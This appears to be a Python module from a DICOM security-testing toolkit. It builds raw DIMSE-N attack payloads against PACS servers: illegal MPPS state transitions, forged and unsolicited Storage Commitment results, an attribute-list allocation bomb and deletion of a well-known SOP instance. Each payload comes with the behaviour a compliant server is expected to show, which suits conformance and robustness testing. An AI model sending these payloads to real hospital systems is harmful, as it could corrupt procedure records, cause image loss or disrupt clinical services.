# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

from ._dimse_n import _dimse_n_metadata, _n_pdata_bytes, _n_service_sequence

class DimseNAttacks:
    """
    DIMSE-N normalized service abuse: MPPS and Storage Commitment.

    The C-services (STORE/FIND/MOVE/GET) get almost all the testing attention,
    but a PACS that supports worklists also speaks N-CREATE/N-SET for Modality
    Performed Procedure Step and N-ACTION/N-EVENT-REPORT for Storage
    Commitment. Those handlers are usually newer, less exercised, and — unlike
    C-STORE — they mutate *workflow state* rather than just storing an object,
    so the interesting failures are logic failures: unauthorized state
    transitions, forged transaction identity, and unsolicited results.

    Each payload is a full A-ASSOCIATE-RQ / P-DATA-TF / A-RELEASE-RQ sequence
    in ``metadata['steps']``; deliver with ``deliver.send_sequence``.
    """

    _MPPS_INSTANCE = '1.2.826.0.1.3680043.10.543.700.1'

    @staticmethod
    def _mpps_dataset(status: str, extra: Optional[List[Element]] = None) -> bytes:
        ds = Dataset()
        ds = ds / Element(0x0040, 0x0252, 'CS', status)   # Performed Procedure Step Status
        ds = ds / Element(0x0040, 0x0253, 'SH', 'C-SCARE')  # PPS ID
        ds = ds / Element(0x0008, 0x0060, 'CS', 'OT')
        for element in (extra or []):
            ds = ds / element
        return ds.encode(implicit_vr=True)

    # -------------------------------------------------------------------------
    # Modality Performed Procedure Step (PS3.4 Annex F)
    # -------------------------------------------------------------------------

    @classmethod
    def mpps_ncreate_dataset_flag_without_data(cls) -> AttackResult:
        """N-CREATE says a data set follows, then sends none.

        MPPS N-CREATE is meaningless without its attribute list, so a handler
        that trusts Command Data Set Type reaches its attribute lookup with
        nothing behind it.
        """
        cmd = N_CREATE_RQ(
            affected_sop_class_uid=MPPS_SOP_CLASS_UID,
            message_id=1,
            data_set_type=0x0102,      # a data set is present
            affected_sop_instance_uid=cls._MPPS_INSTANCE,
        )
        payload, steps = _n_service_sequence(cmd, MPPS_SOP_CLASS_UID, dataset=None)
        return AttackResult(
            name='dimse_n_mpps_ncreate_dataset_flag_without_data',
            category='dimse_n',
            payload=payload,
            description='MPPS N-CREATE-RQ declares a data set but sends only the command',
            expected_behavior='SCP should fail the operation rather than read an '
                              'absent attribute list',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-CREATE-RQ', steps=steps,
                bug_class='command-vs-dataset-mismatch',
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    @classmethod
    def mpps_nset_unknown_instance(cls) -> AttackResult:
        """N-SET against an MPPS instance that was never created."""
        cmd = N_SET_RQ(
            requested_sop_class_uid=MPPS_SOP_CLASS_UID,
            message_id=2,
            data_set_type=0x0102,
            requested_sop_instance_uid='1.2.826.0.1.3680043.10.543.700.999',
        )
        dataset = cls._mpps_dataset('COMPLETED')
        payload, steps = _n_service_sequence(cmd, MPPS_SOP_CLASS_UID, dataset)
        return AttackResult(
            name='dimse_n_mpps_nset_unknown_instance',
            category='dimse_n',
            payload=payload,
            description='MPPS N-SET-RQ updates a Performed Procedure Step that '
                        'no N-CREATE ever established',
            expected_behavior='SCP should return "no such object instance" '
                              '(0x0112), not create or update state',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-SET-RQ', steps=steps,
                bug_class='missing-instance-check',
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    @classmethod
    def mpps_nset_reopen_completed_step(cls) -> AttackResult:
        """N-SET moving a COMPLETED procedure step back to IN PROGRESS.

        PS3.4 F.7.2 makes COMPLETED and DISCONTINUED final. A step that can be
        reopened lets a caller rewrite the performed-procedure record that
        billing and audit read from.
        """
        cmd = N_SET_RQ(
            requested_sop_class_uid=MPPS_SOP_CLASS_UID,
            message_id=3,
            data_set_type=0x0102,
            requested_sop_instance_uid=cls._MPPS_INSTANCE,
        )
        dataset = cls._mpps_dataset('IN PROGRESS')
        payload, steps = _n_service_sequence(cmd, MPPS_SOP_CLASS_UID, dataset)
        return AttackResult(
            name='dimse_n_mpps_nset_reopen_completed_step',
            category='dimse_n',
            payload=payload,
            description='MPPS N-SET-RQ sets Performed Procedure Step Status back '
                        'to IN PROGRESS',
            expected_behavior='SCP must refuse to leave a COMPLETED or '
                              'DISCONTINUED step (PS3.4 F.7.2)',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-SET-RQ', steps=steps,
                bug_class='illegal-state-transition',
                target_field='(0040,0252) Performed Procedure Step Status',
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    @classmethod
    def mpps_nset_final_state_undefined_value(cls) -> AttackResult:
        """N-SET with a Performed Procedure Step Status outside the enum."""
        cmd = N_SET_RQ(
            requested_sop_class_uid=MPPS_SOP_CLASS_UID,
            message_id=4,
            data_set_type=0x0102,
            requested_sop_instance_uid=cls._MPPS_INSTANCE,
        )
        dataset = cls._mpps_dataset('C-SCARE-UNDEF')
        payload, steps = _n_service_sequence(cmd, MPPS_SOP_CLASS_UID, dataset)
        return AttackResult(
            name='dimse_n_mpps_nset_undefined_status',
            category='dimse_n',
            payload=payload,
            description='MPPS N-SET-RQ carries a Performed Procedure Step Status '
                        'outside the defined enumeration',
            expected_behavior='SCP should reject an undefined enumerated value '
                              'rather than store or dispatch on it',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-SET-RQ', steps=steps,
                bug_class='unvalidated-enumerated-value',
                target_field='(0040,0252) Performed Procedure Step Status',
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    @classmethod
    def mpps_ncreate_duplicate_instance(cls) -> AttackResult:
        """Two N-CREATEs claiming the same Affected SOP Instance UID."""
        dataset = cls._mpps_dataset('IN PROGRESS')
        assoc = raw_associate_rq('MPPSSCP', 'C-SCARE-FZ', MPPS_SOP_CLASS_UID)
        first = _n_pdata_bytes(N_CREATE_RQ(
            affected_sop_class_uid=MPPS_SOP_CLASS_UID, message_id=5,
            data_set_type=0x0102,
            affected_sop_instance_uid=cls._MPPS_INSTANCE), dataset)
        second = _n_pdata_bytes(N_CREATE_RQ(
            affected_sop_class_uid=MPPS_SOP_CLASS_UID, message_id=6,
            data_set_type=0x0102,
            affected_sop_instance_uid=cls._MPPS_INSTANCE), dataset)
        steps = [assoc, first, second, raw_release_rq()]
        return AttackResult(
            name='dimse_n_mpps_ncreate_duplicate_instance',
            category='dimse_n',
            payload=b''.join(steps),
            description='Two MPPS N-CREATE-RQs claim the same SOP Instance UID '
                        'in one association',
            expected_behavior='SCP should reject the second with "duplicate SOP '
                              'instance" (0x0111) rather than overwrite the first',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-CREATE-RQ', steps=steps,
                bug_class='duplicate-instance-overwrite',
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    # -------------------------------------------------------------------------
    # Storage Commitment Push Model (PS3.4 Annex J)
    # -------------------------------------------------------------------------

    @staticmethod
    def _commitment_dataset(transaction_uid: str,
                            ref_sop_class_uid: str,
                            ref_sop_instance_uid: str) -> bytes:
        """Build a PS3.4 Table J.3-1 / J.3-2 Storage Commitment dataset.

        (0008,1199) Referenced SOP Sequence must contain an Item (FFFE,E000)
        holding (0008,1150) Referenced SOP Class UID and (0008,1155) Referenced
        SOP Instance UID; placing them at the top level leaves the sequence
        empty so an SCP sees zero requested instances.
        """
        item_ds = Dataset()
        item_ds = item_ds / Element(0x0008, 0x1150, 'UI', ref_sop_class_uid)
        item_ds = item_ds / Element(0x0008, 0x1155, 'UI', ref_sop_instance_uid)
        item_body = item_ds.encode(implicit_vr=True)
        seq_item = struct.pack('<HHI', 0xFFFE, 0xE000, len(item_body)) + item_body

        ds = Dataset()
        ds = ds / Element(0x0008, 0x1195, 'UI', transaction_uid)
        ds = ds / Element.raw(tag=0x00081199, vr='SQ', value=seq_item,
                              length=len(seq_item))
        return ds.encode(implicit_vr=True)

    @classmethod
    def storage_commitment_naction_unstored_instances(cls) -> AttackResult:
        """Commitment request naming instances the SCP never received.

        The SCP must answer with a Failed SOP Sequence. One that reports
        success for objects it does not hold gives the SCU permission to
        delete its only copy.
        """
        dataset = cls._commitment_dataset(
            '1.2.826.0.1.3680043.10.543.701.1',
            CT_IMAGE_STORAGE_SOP_CLASS_UID,
            '1.2.826.0.1.3680043.10.543.701.404',
        )
        cmd = N_ACTION_RQ(
            requested_sop_class_uid=STORAGE_COMMITMENT_SOP_CLASS_UID,
            message_id=7,
            data_set_type=0x0102,
            requested_sop_instance_uid=STORAGE_COMMITMENT_SOP_INSTANCE_UID,
            action_type_id=1,
        )
        payload, steps = _n_service_sequence(
            cmd, STORAGE_COMMITMENT_SOP_CLASS_UID, dataset,
            called_ae='COMMITSCP')
        return AttackResult(
            name='dimse_n_storage_commitment_unstored_instances',
            category='dimse_n',
            payload=payload,
            description='Storage Commitment N-ACTION-RQ requests commitment for '
                        'a SOP Instance the SCP never stored',
            expected_behavior='SCP must report the instance in the Failed SOP '
                              'Sequence, never as committed',
            metadata=_dimse_n_metadata(
                'Storage Commitment', 'N-ACTION-RQ', steps=steps,
                bug_class='false-commitment',
                target_field='(0008,1199) Referenced SOP Sequence',
                target_sop_class=STORAGE_COMMITMENT_SOP_CLASS_UID),
        )

    @classmethod
    def storage_commitment_naction_invalid_action_type(cls) -> AttackResult:
        """Commitment N-ACTION with an action type PS3.4 J does not define."""
        cmd = N_ACTION_RQ(
            requested_sop_class_uid=STORAGE_COMMITMENT_SOP_CLASS_UID,
            message_id=8,
            data_set_type=0x0101,           # no data set
            requested_sop_instance_uid=STORAGE_COMMITMENT_SOP_INSTANCE_UID,
            action_type_id=0xFFFF,
        )
        payload, steps = _n_service_sequence(
            cmd, STORAGE_COMMITMENT_SOP_CLASS_UID, called_ae='COMMITSCP')
        return AttackResult(
            name='dimse_n_storage_commitment_invalid_action_type',
            category='dimse_n',
            payload=payload,
            description='Storage Commitment N-ACTION-RQ uses Action Type ID '
                        '0xFFFF (only 1 is defined)',
            expected_behavior='SCP should return "no such action type" (0x0123) '
                              'without indexing an action table on it',
            metadata=_dimse_n_metadata(
                'Storage Commitment', 'N-ACTION-RQ', steps=steps,
                bug_class='unvalidated-type-dispatch',
                action_type_id=0xFFFF,
                target_sop_class=STORAGE_COMMITMENT_SOP_CLASS_UID),
        )

    @classmethod
    def storage_commitment_unsolicited_event_report(cls) -> AttackResult:
        """N-EVENT-REPORT pushed without any prior N-ACTION request.

        Commitment results normally arrive on a *separate* association from
        the SCP. An implementation that accepts a result it never asked for
        can be told that objects are safely committed by any peer that can
        reach its listening port.
        """
        dataset = cls._commitment_dataset(
            '1.2.826.0.1.3680043.10.543.701.2',
            CT_IMAGE_STORAGE_SOP_CLASS_UID,
            '1.2.826.0.1.3680043.10.543.701.7',
        )
        cmd = N_EVENT_REPORT_RQ(
            affected_sop_class_uid=STORAGE_COMMITMENT_SOP_CLASS_UID,
            message_id=9,
            data_set_type=0x0102,
            affected_sop_instance_uid=STORAGE_COMMITMENT_SOP_INSTANCE_UID,
            event_type_id=1,                # 1 = Storage Commitment Request Successful
        )
        payload, steps = _n_service_sequence(
            cmd, STORAGE_COMMITMENT_SOP_CLASS_UID, dataset,
            called_ae='COMMITSCU')
        return AttackResult(
            name='dimse_n_storage_commitment_unsolicited_event_report',
            category='dimse_n',
            payload=payload,
            description='Unsolicited Storage Commitment N-EVENT-REPORT-RQ reports '
                        'success for a Transaction UID the receiver never issued',
            expected_behavior='Receiver must correlate the Transaction UID to an '
                              'outstanding request it made, and ignore the rest',
            metadata=_dimse_n_metadata(
                'Storage Commitment', 'N-EVENT-REPORT-RQ', steps=steps,
                bug_class='unsolicited-result-acceptance',
                target_field='(0008,1195) Transaction UID',
                target_sop_class=STORAGE_COMMITMENT_SOP_CLASS_UID),
        )

    @classmethod
    def storage_commitment_event_report_invalid_event_type(cls) -> AttackResult:
        """Commitment N-EVENT-REPORT with an event type outside PS3.4 J."""
        cmd = N_EVENT_REPORT_RQ(
            affected_sop_class_uid=STORAGE_COMMITMENT_SOP_CLASS_UID,
            message_id=10,
            data_set_type=0x0101,
            affected_sop_instance_uid=STORAGE_COMMITMENT_SOP_INSTANCE_UID,
            event_type_id=0xFFFF,
        )
        payload, steps = _n_service_sequence(
            cmd, STORAGE_COMMITMENT_SOP_CLASS_UID, called_ae='COMMITSCU')
        return AttackResult(
            name='dimse_n_storage_commitment_invalid_event_type',
            category='dimse_n',
            payload=payload,
            description='Storage Commitment N-EVENT-REPORT-RQ uses Event Type ID '
                        '0xFFFF (only 1 and 2 are defined)',
            expected_behavior='Receiver should return "no such event type" '
                              '(0x0113) without indexing on the value',
            metadata=_dimse_n_metadata(
                'Storage Commitment', 'N-EVENT-REPORT-RQ', steps=steps,
                bug_class='unvalidated-type-dispatch',
                event_type_id=0xFFFF,
                target_sop_class=STORAGE_COMMITMENT_SOP_CLASS_UID),
        )

    # -------------------------------------------------------------------------
    # Generic normalized-service handling
    # -------------------------------------------------------------------------

    @classmethod
    def n_get_attribute_list_bomb(cls, count: int = 8192) -> AttackResult:
        """N-GET whose Attribute Identifier List repeats one tag ``count`` times.

        (0000,1005) is VR AT with VM 1-n, so a long list is legal encoding.
        The question is whether the SCP bounds the list before allocating a
        result per requested attribute.
        """
        cmd = N_GET_RQ(
            requested_sop_class_uid=MPPS_SOP_CLASS_UID,
            message_id=11,
            data_set_type=0x0101,
            requested_sop_instance_uid=cls._MPPS_INSTANCE,
            attribute_identifier_list=[(0x0040, 0x0252)] * count,
        )
        payload, steps = _n_service_sequence(cmd, MPPS_SOP_CLASS_UID)
        return AttackResult(
            name='dimse_n_get_attribute_list_bomb',
            category='dimse_n',
            payload=payload,
            description=f'N-GET-RQ Attribute Identifier List repeats one tag {count} times',
            expected_behavior='SCP should bound the requested attribute list '
                              'before allocating per-attribute state',
            metadata=_dimse_n_metadata(
                'MPPS', 'N-GET-RQ', steps=steps,
                bug_class='unbounded-value-multiplicity',
                target_field='(0000,1005) Attribute Identifier List',
                requested_attribute_count=count,
                target_sop_class=MPPS_SOP_CLASS_UID),
        )

    @classmethod
    def n_delete_well_known_instance(cls) -> AttackResult:
        """N-DELETE aimed at the well-known Storage Commitment SOP instance.

        1.2.840.10008.1.20.1.1 is fixed by the standard and is not a
        deletable object; an SCP that routes it into a generic instance-delete
        path can lose the commitment service for every peer.
        """
        cmd = N_DELETE_RQ(
            requested_sop_class_uid=STORAGE_COMMITMENT_SOP_CLASS_UID,
            message_id=12,
            data_set_type=0x0101,
            requested_sop_instance_uid=STORAGE_COMMITMENT_SOP_INSTANCE_UID,
        )
        payload, steps = _n_service_sequence(
            cmd, STORAGE_COMMITMENT_SOP_CLASS_UID, called_ae='COMMITSCP')
        return AttackResult(
            name='dimse_n_delete_well_known_instance',
            category='dimse_n',
            payload=payload,
            description='N-DELETE-RQ targets the well-known Storage Commitment '
                        'SOP Instance 1.2.840.10008.1.20.1.1',
            expected_behavior='SCP must refuse to delete a standard well-known '
                              'SOP instance',
            metadata=_dimse_n_metadata(
                'Storage Commitment', 'N-DELETE-RQ', steps=steps,
                bug_class='well-known-instance-deletion',
                target_sop_class=STORAGE_COMMITMENT_SOP_CLASS_UID),
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every DIMSE-N normalized-service attack payload."""
        yield cls.mpps_ncreate_dataset_flag_without_data()
        yield cls.mpps_nset_unknown_instance()
        yield cls.mpps_nset_reopen_completed_step()
        yield cls.mpps_nset_final_state_undefined_value()
        yield cls.mpps_ncreate_duplicate_instance()
        yield cls.storage_commitment_naction_unstored_instances()
        yield cls.storage_commitment_naction_invalid_action_type()
        yield cls.storage_commitment_unsolicited_event_report()
        yield cls.storage_commitment_event_report_invalid_event_type()
        yield cls.n_get_attribute_list_bomb()
        yield cls.n_delete_well_known_instance()
